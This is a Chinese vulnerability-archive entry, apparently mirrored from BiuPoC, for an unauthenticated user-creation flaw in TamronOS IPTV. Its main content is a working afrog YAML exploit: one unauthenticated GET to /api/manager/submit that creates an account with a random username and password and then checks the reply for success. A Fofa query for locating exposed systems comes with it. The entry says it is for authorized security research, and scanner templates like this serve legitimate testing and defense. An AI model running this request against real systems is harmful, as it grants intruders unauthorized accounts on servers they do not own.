---
title: 'tamronos-iptv-createuser: TamronOS Iptv 无权限创建用户'
cve: ''
severity: 高危
type: ''
vendor: ''
product: TamronOS Iptv
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tamronos-iptv-createuser.yaml
biupoc_url: https://poc.biu.life/ti/uulT9cR8RySTo5GrGOVPj9mwhDadOiovcNbp_XNRZoIvHHyViRpbLY8NEOe4BmQ4W9qXL1lK9gdErTBJYOsC9C5NYeK3Ge7LwO0oBdoRwjYYKQA
references:
- https://www.modb.pro/db/120386
- http://www.tamronos.com/tutorials
- http://www.tamronos.com/wike/
- https://www.right.com.cn/forum/thread-8354688-1-1.html
- http://www.tamronos.com/
---

# tamronos-iptv-createuser: TamronOS Iptv 无权限创建用户

> 数据来源：[BiuPoC](https://poc.biu.life/ti/uulT9cR8RySTo5GrGOVPj9mwhDadOiovcNbp_XNRZoIvHHyViRpbLY8NEOe4BmQ4W9qXL1lK9gdErTBJYOsC9C5NYeK3Ge7LwO0oBdoRwjYYKQA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：TamronOS Iptv
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

TamronOS Iptv 无权限创建用户Fofa: app="TamronOS-IPTV系统"

## PoC

```yaml
id: tamronos-iptv-createuser

info:
  name: TamronOS Iptv 无权限创建用户
  author: zan8in
  severity: high
  verified: true
  description: |-
    TamronOS Iptv 无权限创建用户
    Fofa: app="TamronOS-IPTV系统"
  tags: tamronos,createuser
  created: 2024/01/07

set:
  user: randomLowercase(6)
  pass: randomLowercase(12)
rules:
  r0:
    request:
      method: GET
      path: /api/manager/submit?group=1&username={{user}}&password={{pass}}
    expression: response.status == 200 && response.body.bcontains(b'"suc":true') && response.body.bcontains(b'"msg":"\u6210\u529f"')
expression: r0()
```

独立文件：[`pocs/2025/2025_tamronos-iptv-createuser-tamronos-iptv-无权限创建用户.yaml`](../../pocs/2025/2025_tamronos-iptv-createuser-tamronos-iptv-无权限创建用户.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/tamronos-iptv-createuser.yaml
- https://www.modb.pro/db/120386
- http://www.tamronos.com/tutorials
- http://www.tamronos.com/wike/
- https://www.right.com.cn/forum/thread-8354688-1-1.html
- http://www.tamronos.com/
